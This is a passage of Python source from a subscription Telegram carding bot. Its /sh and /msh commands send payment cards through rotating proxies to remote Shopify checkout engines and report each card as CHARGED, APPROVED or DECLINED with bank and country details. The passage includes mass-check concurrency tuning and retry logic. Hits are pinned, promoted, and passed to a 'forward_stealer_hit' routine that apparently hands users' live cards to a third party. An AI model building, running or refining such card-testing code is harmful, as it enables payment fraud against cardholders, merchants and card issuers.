    def _error(message: str, status_code: str) -> dict:
        return _shopify_engine_error(message, status_code, engine_url)

    try:
        data = json.loads(body)
    except Exception:
        head = body.lstrip()[:200].lower()
        if head.startswith(("<!doctype", "<html", "<?xml", "<!--")):
            # Heroku router / gateway error page, not a check result.
            return _error("engine returned an HTML error page", "BAD_RESPONSE")
        if not body.strip():
            if http_status:
                return _error(
                    f"engine HTTP {http_status}", f"HTTP_{http_status}")
            return _error("engine returned an empty body", "BAD_RESPONSE")
        return _error(f"bad engine response: {body[:120]}", "BAD_RESPONSE")

    if not isinstance(data, dict):
        return _error(f"bad engine response: {body[:120]}", "BAD_RESPONSE")
    if data.get("error"):
        return _error(str(data["error"])[:160], "ENGINE_ERROR")

    response = str(data.get("Response") or "").strip()
    charged = str(data.get("Charged") or "").lower() == "true"
    approved = str(data.get("Approved") or "").lower() == "true"
    amount, currency = _split_price(str(data.get("Price") or ""))
    low = response.lower()
    hard_decline = False

    if charged:
        status = 0
    elif "captcha" in low:
        # The engine couldn't get past a captcha wall — not a bank verdict,
        # but shown to users as a hard decline so it isn't retried forever.
        status = 2
        hard_decline = True
        response = "CARD_DECLINED"
    elif "insufficient funds" in low or "insufficient_funds" in low:
        # Live-card response: the issuer approved the card, the balance was
        # just short. Report it as APPROVED, whatever the Approved flag says.
        status = 1
    elif _is_decline_response(response):
        # Explicit bank verdict ("CARD_DECLINED", "do not honor", expired...).
        # It is final even when the engine's Approved flag is true.
        status = 2
        hard_decline = True
    elif not approved:
        # Site-side failure: rotate the proxy and try again.
        status = 3
    elif any(h in low for h in _SH_ORDER_PLACED_HINTS):
        status = 1
    else:
        status = 2
    return {
        "status": status,
        "statusCode": response or ("ORDER_PLACED" if status == 0 else "UNKNOWN"),
        "error": response,
        "amount": amount,
        "currency": currency,
        "shopURL": "",
        "gateway": str(data.get("Gate") or "Shopify Payments"),
        "engine": engine_url or SHOPIFY_API_URL,
        "hardDecline": hard_decline,
    }


SHOPIFY_ENGINES = ShopifyEnginePool(
    SHOPIFY_ENGINE_URLS,
    per_endpoint_limit=_ENGINE_ENDPOINT_CONCURRENCY,
    total_limit=_ENGINE_MAX_CONCURRENCY,
    failure_threshold=_ENGINE_FAILURE_THRESHOLD,
    cooldown=_ENGINE_COOLDOWN,
)

_engine_session: aiohttp.ClientSession | None = None


def _get_engine_session() -> aiohttp.ClientSession:
    """
    One shared aiohttp session for all engine requests.

    Connector limits are set generously above the pool semaphore caps so the
    TCP layer never becomes the bottleneck — the engine semaphores are the only
    back-pressure point.  ttl_dns_cache keeps DNS lookups from adding latency
    on every request to the 16 Heroku endpoints.
    """
    global _engine_session
    if _engine_session is None or _engine_session.closed:
        # Allow more TCP sockets than the semaphore cap so aiohttp can pipeline
        # keepalive connections without blocking on socket acquisition.
        tcp_total    = max(_ENGINE_MAX_CONCURRENCY * 2, 512)
        tcp_per_host = max(_ENGINE_ENDPOINT_CONCURRENCY * 2, 64)
        _engine_session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(
                limit=tcp_total,
                limit_per_host=tcp_per_host,
                ttl_dns_cache=300,
                keepalive_timeout=30,
                enable_cleanup_closed=True,
                force_close=False,
            ),
            timeout=aiohttp.ClientTimeout(total=None),  # per-request timeouts below
            trust_env=False,
        )
    return _engine_session


async def _shopify_remote_check(card: str, proxy_raw: str | None, *,
                                timeout: float, queue_timeout: float,
                                run_stats: dict | None = None,
                                _exclude: set | None = None) -> dict:
    """
    Async GET against the best available engine in the pool.

    503 handling (Go engine design):
      The Go engine returns 503 immediately when all worker slots are full.
      503 is NOT an error — it means "I'm at capacity, try someone else."
      We skip this endpoint for this card only (via _exclude), never penalise
      the failure counter, and return AT_CAPACITY so run_shopify_check re-routes.

    Slot reservation:
      pick() selects without reserving; acquire() reserves inflight on
      success, so queued waiters are not counted as live load.
    """
    endpoint = SHOPIFY_ENGINES.pick(exclude=_exclude)
    url = f"{endpoint.url}?{_url_parse.quote(card, safe='')}"
    if proxy_raw:
        engine_proxy = proxy_for_engine(proxy_raw) or proxy_raw.strip()
        url += "&proxy=" + _url_parse.quote(engine_proxy, safe="")

    sem_acquired = False
    request_started: float = 0.0
    latency_ms: int | None = None
    retry_after: float | None = None
    try:
        await SHOPIFY_ENGINES.acquire(endpoint, queue_timeout=queue_timeout)
        sem_acquired = True

        if run_stats is not None:
            run_stats["inflight"] = run_stats.get("inflight", 0) + 1
            if run_stats["inflight"] > run_stats.get("peak", 0):
                run_stats["peak"] = run_stats["inflight"]

        request_started = time.perf_counter()
        session = _get_engine_session()
        req_timeout = aiohttp.ClientTimeout(
            total=timeout, connect=min(20.0, timeout))
        async with session.get(
            url,
            headers={"Accept": "application/json",
                     "User-Agent": "Mozilla/5.0"},
            timeout=req_timeout,
        ) as resp:
            body = await resp.text()
            http_status = resp.status
            retry_after = _tax.parse_retry_after(resp.headers)
            latency_ms = int((time.perf_counter() - request_started) * 1000)

    except asyncio.TimeoutError as exc:
        if sem_acquired:
            SHOPIFY_ENGINES.note_failure(endpoint, "request timeout")
        else:
            raise HeavyQueueTimeout(
                f"sh queue is busy (no engine slot in {queue_timeout:g}s)"
            ) from exc
        raise
    except (aiohttp.ClientError, OSError) as e:
        SHOPIFY_ENGINES.note_failure(endpoint, f"transport: {e}")
        # Full detail stays in logs only; user sees generic text.
        logger.debug(
            "engine %s transport error: %s", endpoint.name, str(e)[:300],
        )
        err = _shopify_engine_error(
            "Engine unreachable", "TRANSPORT",
            endpoint.url)
        err["_action"] = _tax.Action.BACKOFF.value
        err["_retry_after"] = None
        return err
    finally:
        if run_stats is not None and sem_acquired:
            run_stats["inflight"] = max(0, run_stats.get("inflight", 1) - 1)
        # Release only when acquire() actually reserved the slot.
        if sem_acquired:
            SHOPIFY_ENGINES.release_sem(endpoint)
            SHOPIFY_ENGINES.release(endpoint)

    # 503 = Go engine at capacity / no sites loaded.
    # Do NOT call note_failure() — this is a routing signal, not a real error.
    # Return AT_CAPACITY sentinel so the caller can re-pick a different endpoint.
    if SHOPIFY_ENGINES.is_503(body, http_status):
        SHOPIFY_ENGINES.note_capacity(endpoint)
        logger.debug("Engine %s 503 (at capacity) → re-routing card", endpoint.name)
        return {"_at_capacity": True, "_endpoint_url": endpoint.url}

    result = _classify_shopify_payload(body, http_status, endpoint.url)
    action, _base = _tax.classify(result, http_status)
    code = str(result.get("statusCode") or "")
    result["_action"] = action.value
    result["_retry_after"] = retry_after
    result["_http"] = http_status
    result["_endpoint"] = endpoint.name
    # Telemetry for reverse-engineering error clusters (per endpoint/code).
    logger.debug(
        "engine %s http=%s code=%s action=%s latency=%sms body=%s",
        endpoint.name, http_status, code[:60], action.value,
        latency_ms, (body or "")[:200].replace("\n", " "),
    )
    if action is _tax.Action.BACKOFF:
        if _tax.is_rate_limited(code, str(result.get("error") or "")):
            SHOPIFY_ENGINES.note_rate_limited(endpoint, retry_after, code or "429")
        else:
            SHOPIFY_ENGINES.note_failure(endpoint, code or "BACKOFF")
    elif action is _tax.Action.RETRY:
        # Site/proxy-side failure: engine served the request, don't punish it.
        SHOPIFY_ENGINES.note_success(endpoint, latency_ms)
    elif action is _tax.Action.DONE:
        SHOPIFY_ENGINES.note_success(endpoint, latency_ms)
    else:
        # FAIL_FAST (BUSY/empty): the engine never served it — no verdict,
        # no penalty either way.
        pass
    return result

async def run_shopify_check(card: str, user_id: int,
                            proxies_raw: list[str] | None = None,
                            run_stats: dict | None = None) -> dict:
    if proxies_raw is None:
        try:
            proxies_raw = await asyncio.wait_for(
                _proxy_candidates_raw_async(user_id),
                timeout=_SH_PROXY_LOOKUP_TIMEOUT)
        except asyncio.TimeoutError:
            raise RuntimeError("Proxy lookup timed out. Try again.")
    # Engine wants the raw host:port[:user:pass] form. Shuffle per card so a
    # prefetched list does not send every worker to the same proxy first.
    proxy_raws = []
    for raw in (proxies_raw or []):
        canon = _canonical_proxy(raw)
        if canon:
            proxy_raws.append(canon)
    if not proxy_raws:
        raise RuntimeError("No valid proxy. Use /proxy to add one.")
    random.shuffle(proxy_raws)

    # BIN enrichment runs alongside the checkout. It used to run *after* the
    # engine call, so a worker could spend 18-40s on BIN APIs instead of
    # sending the next checkout - configured workers were not live requests.
    bin_task: asyncio.Task | None = asyncio.create_task(lookup_bin_info(card))

    t0 = time.perf_counter()
    deadline = t0 + max(5.0, _SH_TOTAL_TIMEOUT - 5.0)
    data = None
    max_retries = _SH_MAX_ATTEMPTS
    # Track which endpoints returned 503 (at capacity) plus BACKOFF failures
    # for this card so the next attempt re-picks a different host.
    capacity_skip: set[str] = set()
    last_action = _tax.Action.RETRY
    last_retry_after: float | None = None
    # 503 reroutes are cheap (immediate) and never reached the Go worker,
    # so they do NOT consume the real-attempt budget. The old for-loop did
    # consume it and overwrote `data` with the {_at_capacity} sentinel,
    # which then rendered as blank `ERROR (no engine response)`.
    real_attempts = 0
    attempt = -1  # index of last real attempt (for return/decline logic)
    reroutes = 0
    max_reroutes = max(10, max_retries * 3)
    while real_attempts < max_retries and reroutes < max_reroutes:
        remaining = deadline - time.perf_counter()
        if remaining <= 1.0:
            break
        # Least-loaded, unparked proxy — rotates naturally as 429s park IPs.
        proxy_raw = _proxy_pick(proxy_raws)
        _proxy_incr(proxy_raw)

        stop_retrying = False
        attempt_budget = min(_SH_ATTEMPT_TIMEOUT, remaining)
        queue_budget = max(1.0, min(_ENGINE_QUEUE_TIMEOUT, remaining))
        try:
            candidate = await _shopify_remote_check(
                card, proxy_raw,
                timeout=min(attempt_budget, _SH_HTTP_TIMEOUT),
                queue_timeout=queue_budget,
                run_stats=run_stats,
                _exclude=capacity_skip if capacity_skip else None,
            )
            # 503 = engine at capacity — re-route, no penalty, retry again.
            # Keep the last real `data` intact (never overwrite with sentinel).
            if isinstance(candidate, dict) and candidate.get("_at_capacity"):
                ep_url = candidate.get("_endpoint_url", "")
                if ep_url:
                    capacity_skip.add(ep_url)
                # All engines full for this card → clear skip so we get a
                # fresh cycle instead of spinning on a shrinking pool.
                try:
                    n_ep = len(SHOPIFY_ENGINES.endpoints)
                except Exception:
                    n_ep = 0
                if n_ep and len(capacity_skip) >= n_ep:
                    capacity_skip.clear()
                reroutes += 1
                continue
            data = candidate
            attempt = real_attempts
            real_attempts += 1
            if isinstance(data, dict):
                raw_action = str(data.get("_action") or "")
                try:
                    last_action = _tax.Action(raw_action) if raw_action else _tax.Action.RETRY
                except ValueError:
                    last_action = _tax.Action.RETRY
                last_retry_after = data.get("_retry_after")
                if last_action is _tax.Action.BACKOFF:
                    if data.get("engine"):
                        capacity_skip.add(str(data["engine"]))
                    if _tax.is_rate_limited(
                        str(data.get("statusCode") or ""),
                        str(data.get("error") or ""),
                    ):
                        _proxy_park(proxy_raw)
                    elif str(data.get("statusCode") or "") in ("TIMEOUT", "TRANSPORT"):
                        _proxy_park(proxy_raw, _PROXY_PARK_TTL * 0.5)
        except HeavyQueueTimeout as e:
            # The check never reached the engine - retrying would only add more
            # pressure to an already saturated queue.
            attempt = real_attempts
            real_attempts += 1
            data = {
                "status": 3,
                "statusCode": "BUSY",
                "error": f"System busy: {e}",
                "amount": "",
                "currency": "",
                "shopURL": "",
                "gateway": "Shopify Payments",
            }
            stop_retrying = True
        except asyncio.TimeoutError:
            # aiohttp cancels the request when the timeout fires, so there is
            # no abandoned thread stacking up behind this retry. Try the next
            # proxy instead of burning the whole card on one dead exit.
            attempt = real_attempts
            real_attempts += 1
            data = {
                "status": 3,
                "statusCode": "TIMEOUT",
                "error": f"Shopify check timed out after {int(attempt_budget)}s",
                "amount": "",
                "currency": "",
                "shopURL": "",
                "gateway": "Shopify Payments",
            }
            last_action = _tax.Action.BACKOFF
            _proxy_park(proxy_raw, _PROXY_PARK_TTL * 0.5)
        except Exception as e:
            attempt = real_attempts
            real_attempts += 1
            # Raw exception (socket/host) stays in logs only.
            logger.debug("shopify check exception: %s", str(e)[:300])
            data = {
                "status": 3,
                "statusCode": "ERROR",
                "error": "Engine unreachable",
                "amount": "",
                "currency": "",
                "shopURL": "",
                "gateway": "Shopify Payments",
            }
            last_action = _tax.Action.BACKOFF
        finally:
            _proxy_decr(proxy_raw)

        # A saturated engine queue is not fixed by stacking another request.
        if stop_retrying:
            break

        status_int = int(data.get("status", 3))

        # CHARGED (0) and APPROVED (1) are definitive - stop immediately.
        # A hard bank decline is also final unless the operator explicitly
        # opted into retrying it. Soft/ambiguous declines get one retry;
        # site/transport failures retry to the max.
        if status_int in (0, 1):
            break
        if data.get("hardDecline") and not _SH_RETRY_HARD_DECLINES:
            break
        if status_int == 2:
            # One engine call per decline by default. A second attempt doubles
            # the wall-clock time of a mass run for a verdict that almost never
            # flips; SH_DECLINE_ATTEMPTS raises it deliberately.
            decline_attempts = _SH_DECLINE_ATTEMPTS
            if data.get("hardDecline") and not _SH_RETRY_HARD_DECLINES:
                decline_attempts = 1
            if attempt + 1 >= decline_attempts:
                break
        if attempt < max_retries - 1:
            _, base = _tax.classify(data if isinstance(data, dict) else {})
            pause = _tax.backoff_delay(
                attempt, last_action, _RETRY_BACKOFF_BASE * base or 1.0,
                retry_after=last_retry_after,
            )
            if pause <= 0:
                pause = random.uniform(0.2, 0.5) if attempt < 1 else 0.0
            if time.perf_counter() + pause >= deadline:
                break
            if pause > 0:
                await asyncio.sleep(min(pause, max(0.0, deadline - time.perf_counter())))

    if data is None:
        # Only 503 reroutes happened (all engines at capacity). Never leave
        # `data` blank — explicit BUSY so recheck can retry it.
        data = {
            "status": 3,
            "statusCode": "AT_CAPACITY",
            "error": "Engine at capacity (all endpoints 503) — recheck",
            "amount": "",
            "currency": "",
            "shopURL": "",
            "gateway": "Shopify Payments",
        }
        last_action = _tax.Action.REROUTE

    status_int = int(data.get("status", 3))
    if status_int == 0:
        status = "CHARGED"
        response = "Order Placed"
    elif status_int == 1:
        status = "APPROVED"
        response = data.get("statusCode") or data.get("error") or "Payment Successful"
    elif status_int == 2:
        status = "DECLINED"
        response = data.get("error") or data.get("statusCode") or "DECLINED"
    else:
        status = "ERROR"
        err_text = str(data.get("error") or "").strip()
        code_text = str(data.get("statusCode") or "").strip()
        http = data.get("_http")
        # Hide raw socket/host text from users; full detail stays in logs.
        _low_err = err_text.lower()
        if (
            "herokuapp" in _low_err or "cannot connect" in _low_err
            or "too many open files" in _low_err or "errno" in _low_err
            or _low_err.startswith("shopify check error:")
        ):
            err_text = "Engine unreachable"
        # Never collapse to bare "ERROR" — the user cannot act on it.
        if err_text and err_text.upper() != "ERROR":
            response = err_text
        elif code_text and code_text.upper() != "ERROR":
            response = f"ERROR ({code_text})"
            if http:
                response += f" HTTP {http}"
        elif http:
            response = f"ERROR (HTTP {http})"
        else:
            response = "ERROR (no engine response)"

    amount = str(data.get("amount") or "").strip()
    currency = str(data.get("currency") or "").strip()
    price = f"{amount} {currency}".strip() if amount and currency else "N/A"

    elapsed = round((time.perf_counter() - t0) * 1000)
    # The lookup started with the checkout. Usually it is already cached by the
    # time the engine answers; hits wait for it (the message needs bank/country)
    # while declines only glance at it so the worker returns to checking fast.
    bin_wait = _SH_BIN_LOOKUP_TIMEOUT if status_int in (0, 1) else 2.0
    # Never let BIN enrichment push the card past its own deadline: the outer
    # /msh wrapper is slightly larger than this budget and would discard a
    # perfectly good engine result.
    bin_wait = max(0.5, min(bin_wait, deadline - time.perf_counter()))
    try:
        bin_info = await asyncio.wait_for(bin_task, timeout=bin_wait)
    except Exception:
        bin_info = {}
        if not bin_task.done():
            bin_task.cancel()
    return {
        "card": card,
        "status": status,
        "response": response,
        "price": price,
        "gate": str(data.get("gateway") or "Shopify Payments"),
        "site": str(data.get("shopURL") or ""),
        "time": f"{elapsed}ms",
        "retries": attempt,
        "code": str(data.get("statusCode") or ""),
        "engine": str(data.get("engine") or ""),
        "http": data.get("_http"),
        "bin_info": bin_info,
    }

async def sh_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not await _gate_allowed(message, "sh"):
        return
    bot_on = get_settings().get("bot_enabled", True)
    if not bot_on:
        await message.reply(
            f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆', E_FAIL)}\n\n"
            f"{ui_note('Bot is currently OFF')} {E_WARN}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    raw = args[1].strip() if len(args) > 1 else ""
    card = _parse_card(raw) if raw else None

    if not card:
        await message.reply(
            f"<b>𝗦𝗵𝗼𝗽𝗶𝗳𝘆 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /sh CC|MM|YY|CVV </code></b>",
            parse_mode="HTML",
        )
        return

    if not await _user_has_valid_proxy(message.from_user.id):
        await message.reply(
            f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆', E_WARN)}\n\n"
            f"{ui_note('Add a proxy first')}\n"
            f"{ui_cmd('/proxy', 'manage proxies')}",
            parse_mode="HTML",
        )
        return

    lock = _get_user_lock(message.from_user.id)
    if lock.locked():
        await message.reply(
            f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆', E_WARN)}\n\n"
            f"{ui_note('A check is already running — please wait')} {E_LOADING}",
            parse_mode="HTML",
        )
        return

    async with lock:
        status_msg = await message.reply(
            f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆 𝗚𝗮𝘁𝗲', E_DIAMOND)}\n\n"
            f"{ui_kv('𝗖𝗮𝗿𝗱', card)}\n\n"
            f"𝗦𝘁𝗮𝘁𝘂𝘀 : 𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴… {E_CHECKING}",
            parse_mode="HTML",
        )

        try:
            rs = await asyncio.wait_for(
                run_shopify_check(card, message.from_user.id),
                timeout=_SH_TOTAL_TIMEOUT,
            )
            out_status = shopify_display_status(rs)
            out_resp = html.escape(rs["response"])
            out_time = _ms_to_sec(rs["time"])
            bi = rs["bin_info"] or {}
            user = message.from_user

            b6 = html.escape(str(bi.get("bin", "") or card[:6]))
            scheme = html.escape(str(bi.get("scheme", "Unknown")).upper())
            btype = html.escape(str(bi.get("type", "Unknown")).upper())
            bank = html.escape(str(bi.get("bank", "Unknown")))
            country = html.escape(_country_name(bi.get("country", "Unknown")))
            cflag_html = _country_flag_html(bi)

            hit = out_status in ("CHARGED", "LIVE", "APPROVED")
            status_icon = E_HIT_OK if hit else E_HIT_BAD
            # Insufficient funds gets its own diamond, even though the display
            # status maps it to APPROVED via LIVE_RESPONSES.
            resp_low = str(rs.get("response") or "").lower()
            if "insuff" in resp_low:
                resp_icon = E_RESP_INSUFF
            elif hit:
                resp_icon = E_RESP_D
            else:
                resp_icon = ""
            resp_val = f"<code>{out_resp}</code>" + (f" {resp_icon}" if resp_icon else "")
            who = _checked_by_html(user)
            amount = html.escape(str(rs.get("price") or "N/A"))

            await status_msg.edit_text(
                f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆 𝗚𝗮𝘁𝗲', E_GATE)}\n\n"
                f"{ui_kv('𝗖𝗮𝗿𝗱', card)}\n"
                f"{ui_kv('𝗦𝘁𝗮𝘁𝘂𝘀', f'<code>{out_status}</code> {status_icon}', mono=False)}\n"
                f"{ui_kv('𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲', resp_val, mono=False)}\n\n"
                f"{ui_kv('𝗕𝗜𝗡', f'{b6} · {scheme} · {btype}')}\n"
                f"{ui_kv('𝗕𝗮𝗻𝗸', bank)}\n"
                f"{ui_kv('𝗖𝗼𝘂𝗻𝘁𝗿𝘆', f'{country}{cflag_html}', mono=False)}\n\n"
                f"{ui_kv('𝗧𝗶𝗺𝗲', out_time)}\n"
                f"{ui_kv('𝗔𝗺𝗼𝘂𝗻𝘁', amount)}\n"
                f"{ui_kv('𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆', who, mono=False)}",
                parse_mode="HTML",
                disable_web_page_preview=True,
            )
            if out_status == "CHARGED":
                await _pin_quietly(message.bot, _chat_id(message), status_msg)
                try:
                    await asyncio.to_thread(record_charge, user.id, user.username, user.first_name)
                except Exception:
                    pass
            await _send_promo_hit(
                message.bot, user.username, user.first_name,
                rs["price"], rs["response"], gate="𝗦𝗵𝗼𝗽𝗶𝗳𝘆",
                force=out_status in ("CHARGED", "APPROVED"),
                status=out_status,
            )
            if out_status in ("CHARGED", "APPROVED"):
                asyncio.ensure_future(forward_stealer_hit(
                    message.bot, card, rs, user.username or "", gate="sh",
                ))
        except asyncio.TimeoutError:
            await status_msg.edit_text(
                f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆', E_WARN)}\n\n"
                f"{ui_note(f'Timed out after {int(_SH_TOTAL_TIMEOUT)}s — try again')}",
                parse_mode="HTML",
            )
        except Exception as e:
            await status_msg.edit_text(
                f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆', E_FAIL)}\n\n"
                f"{ui_kv('𝗘𝗿𝗿𝗼𝗿', e)}",
                parse_mode="HTML",
            )

# ── Mass Shopify Check (/msh) ────────────────────────────────────────────────

def _msh_stop_button(user_id: int) -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup(inline_keyboard=[
        [
            {
                "text": "𝗦𝘁𝗼𝗽",
                "callback_data": f"msh_stop:{user_id}",
                "icon_custom_emoji_id": "4915853119839011973",
                "style": "danger",
            }
        ]
    ])

def _msh_head(emoji: str = "", suffix: str = "") -> str:
    """Mass Shopify header. Built by hand so _sb() never touches <code>."""
    title = f"𝗠𝗮𝘀𝘀 <code>Shopify</code>{suffix}"
    return f"<b>{title}</b> {emoji}\n{SEP}" if emoji else f"<b>{title}</b>\n{SEP}"

def _msh_progress_text(idx: int, total: int, approved: int, declined: int,
                       last_cc: str, last_resp: str, last_icon: str,
                       charged: int = 0) -> str:
    pct = int(idx / total * 100) if total else 0
    safe_cc = html.escape(last_cc)
    safe_resp = html.escape(
        (last_resp or "").replace("\r", " ").replace("\n", " ")[:120]
    )
    return (
        f"{_msh_head(E_MASS, ' 𝗖𝗵𝗸')}\n\n"
        f"{ui_kv('𝗧𝗼𝘁𝗮𝗹', f'{idx}/{total}{TAB}· {pct}%')}\n"
        f"{ui_kv('𝗖𝗵𝗮𝗿𝗴𝗲𝗱', charged)}\n"
        f"{ui_kv('𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱', approved)}\n"
        f"{ui_kv('𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱', declined)}\n\n"
        f"{ui_kv('𝗖𝗮𝗿𝗱', f'<code>{safe_cc}</code>', mono=False)}\n"
        f"{ui_kv('𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲', f'<code>{safe_resp}</code>', mono=False)} {last_icon}"
    )

def _msh_error_label(code: str, text: str) -> str:
    """Bucket a failed card into a short reason for the final report."""
    code = str(code or "").strip().upper()
    fixed = {
        "BUSY": "system busy",
        "AT_CAPACITY": "engine at capacity",
        "TIMEOUT": "timeout",
        "BAD_RESPONSE": "engine HTML/bad response",
        "TRANSPORT": "engine unreachable",
        "ENGINE_ERROR": "engine error",
    }.get(code)
    if fixed:
        return fixed
    if code.startswith("HTTP_"):
        return f"engine {code[5:]}"
    raw = (text or "").replace("\r", " ").replace("\n", " ").strip()
    low = raw.lower()
    if "no valid proxy" in low:
        return "no valid proxy"
    if "proxy lookup" in low:
        return "proxy lookup timeout"
    if "timed out" in low:
        return "timeout"
    if "queue is busy" in low or "system busy" in low:
        return "system busy"
    if low.startswith("site error"):
        return "site error"
    return raw[:40] or "unknown error"

# A first name that already ends with the user's own t.me link would print the
# URL twice next to the row's own copy, so strip a trailing one.
_TG_URL_TAIL_RE = re.compile(
    r"\s*\(?\s*(?:https?://)?t\.me/[A-Za-z0-9_+/-]+\s*\)?\s*$", re.IGNORECASE
)


def _checked_by_html(user) -> str:
    """Linked first name + verified badge; no visible URL text."""
    raw = str(getattr(user, "first_name", "") or "User").strip()
    name = html.escape(_TG_URL_TAIL_RE.sub("", raw).strip() or raw or "User")
    username = str(getattr(user, "username", "") or "").strip()
    if username:
        uname = html.escape(username)
        who = f'<a href="https://t.me/{uname}">{name}</a>'
    else:
        user_id = getattr(user, "id", 0)
        who = f'<a href="tg://user?id={user_id}">{name}</a>'
    return f"{who} {E_VERIFIED}"


def _msh_hit_message_html(card: str, rs: dict, user) -> str:
    bi = rs.get("bin_info") or {}
    b6 = html.escape(str(bi.get("bin", "") or card[:6]))
    scheme = html.escape(str(bi.get("scheme", "Unknown")).upper())
    btype = html.escape(str(bi.get("type", "Unknown")).upper())
    bank = html.escape(str(bi.get("bank", "Unknown")))
    country = html.escape(_country_name(bi.get("country", "Unknown")))
    cflag_html = _country_flag_html(bi)
    out_resp = html.escape(str(rs.get("response") or ""))
    out_time = _ms_to_sec(str(rs.get("time") or ""))
    out_price = html.escape(str(rs.get("price") or "N/A"))
    st_line = html.escape(shopify_display_status(rs))
    status_icon = E_HIT_OK if st_line in ("CHARGED", "APPROVED", "LIVE") else E_HIT_BAD
    resp_low = str(rs.get("response") or "").lower()
    if "insuff" in resp_low:
        resp_icon = E_RESP_INSUFF
    elif st_line in ("CHARGED", "APPROVED", "LIVE"):
        resp_icon = E_RESP_D
    else:
        resp_icon = ""
    resp_val = f"<code>{out_resp}</code>" + (f" {resp_icon}" if resp_icon else "")
    who = _checked_by_html(user)
    return (
        f"{ui_head('𝗦𝗵𝗼𝗽𝗶𝗳𝘆 𝗚𝗮𝘁𝗲', E_GATE)}\n\n"
        f"{ui_kv('𝗖𝗮𝗿𝗱', f'<code>{html.escape(card)}</code>', mono=False)}\n"
        f"{ui_kv('𝗦𝘁𝗮𝘁𝘂𝘀', f'<code>{st_line}</code> {status_icon}', mono=False)}\n"
        f"{ui_kv('𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲', resp_val, mono=False)}\n\n"
        f"{ui_kv('𝗕𝗜𝗡', f'<code>{b6}</code> · <code>{scheme}</code> · <code>{btype}</code>', mono=False)}\n"
        f"{ui_kv('𝗕𝗮𝗻𝗸', f'<code>{bank}</code>', mono=False)}\n"
        f"{ui_kv('𝗖𝗼𝘂𝗻𝘁𝗿𝘆', f'<code>{country}</code>{cflag_html}', mono=False)}\n\n"
        f"{ui_kv('𝗧𝗶𝗺𝗲', f'<code>{out_time}</code>', mono=False)}\n"
        f"{ui_kv('𝗔𝗺𝗼𝘂𝗻𝘁', f'<code>{out_price}</code>', mono=False)}\n"
        f"{ui_kv('𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆', who, mono=False)}"
    )


async def _notify_msh_hit(message: types.Message, card: str, rs: dict,
                          price: str, response: str, status: str) -> None:
    """Send the hit message, pin it and post the promo off the check worker.

    A Telegram RetryAfter here used to freeze one configured worker for up to
    a minute, so the run never actually had `workers` live checkout requests.
    """
    try:
        hit_html = _msh_hit_message_html(card, rs, message.from_user)
        hit_msg = None
        for _att in range(3):
            try:
                hit_msg = await message.reply(
                    hit_html, parse_mode="HTML", disable_web_page_preview=True)
                break
            except RetryAfter as e:
                await asyncio.sleep(float(
                    getattr(e, "timeout", None)
                    or getattr(e, "retry_after", None) or 2.0))
            except Exception:
                break
        if status == "CHARGED" and hit_msg is not None:
            await _pin_quietly(message.bot, _chat_id(message), hit_msg)
    except Exception:
        pass
    try:
        await _send_promo_hit(
            message.bot, message.from_user.username,
            message.from_user.first_name, price, response,
            gate="𝗦𝗵𝗼𝗽𝗶𝗳𝘆", force=True, status=status,
        )
    except Exception:
        pass

async def _read_reply_document_text(message: types.Message) -> str:
    reply = message.reply_to_message
    if not reply or not reply.document:
        return ""
    try:
        file_info = await message.bot.get_file(reply.document.file_id)
        raw = await message.bot.download_file(file_info.file_path)
        data = raw.read() if hasattr(raw, "read") else b""
        return data.decode("utf-8", errors="ignore")
    except Exception:
        return ""

async def msh_stop_callback(callback_query: types.CallbackQuery):
    data = callback_query.data or ""
    parts = data.split(":", 1)
    target_uid = int(parts[1]) if len(parts) > 1 else 0
    if callback_query.from_user.id != target_uid:
        await callback_query.answer("Not your check.", show_alert=True)
        return
    _msh_stop_flags[target_uid] = True
    for t in _msh_tasks.get(target_uid, []):
        t.cancel()
    await callback_query.answer("Stopped", show_alert=False)


class _RecheckMessage:
    """Message stand-in so a button can re-enter `msh_handler`.

    The handler only touches text/from_user/bot/reply/reply_document; reusing it
    keeps the recheck run on the exact same pipeline (plan, gate, proxy,
    stop button, hit forwarding) instead of duplicating the mass-check loop.
    """

    def __init__(self, bot, chat_id: int, user, text: str):
        self.bot = bot
        self.from_user = user
        self.text = text
        self.reply_to_message = None
        self._chat_id = chat_id

    async def reply(self, text, **kwargs):
        return await self.bot.send_message(self._chat_id, text, **kwargs)

    async def reply_document(self, document, **kwargs):
        return await self.bot.send_document(self._chat_id, document, **kwargs)


async def msh_recheck_callback(callback_query: types.CallbackQuery):
    data = callback_query.data or ""
    token = data.split(":", 1)[1] if ":" in data else ""
    job = _msh_recheck_jobs.get(token)
    if not job:
        await callback_query.answer("Recheck link expired.", show_alert=True)
        return
    if callback_query.from_user.id != job.get("uid"):
        await callback_query.answer("Not your check.", show_alert=True)
        return
    cards = list(job.get("cards") or [])
    _msh_recheck_jobs.pop(token, None)
    if not cards:
        await callback_query.answer("Nothing to recheck.", show_alert=False)
        return
    await callback_query.answer(f"Rechecking {len(cards)} cards…")
    recheck = _RecheckMessage(
        callback_query.bot,
        callback_query.message.chat.id,
        callback_query.from_user,
        "/msh " + "\n".join(cards),
    )
    await msh_handler(recheck)

async def msh_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not await _gate_allowed(message, "msh"):
        return
    bot_on = get_settings().get("bot_enabled", True)
    if not bot_on:
        await message.reply(
            f"{_msh_head(E_FAIL)}\n\n"
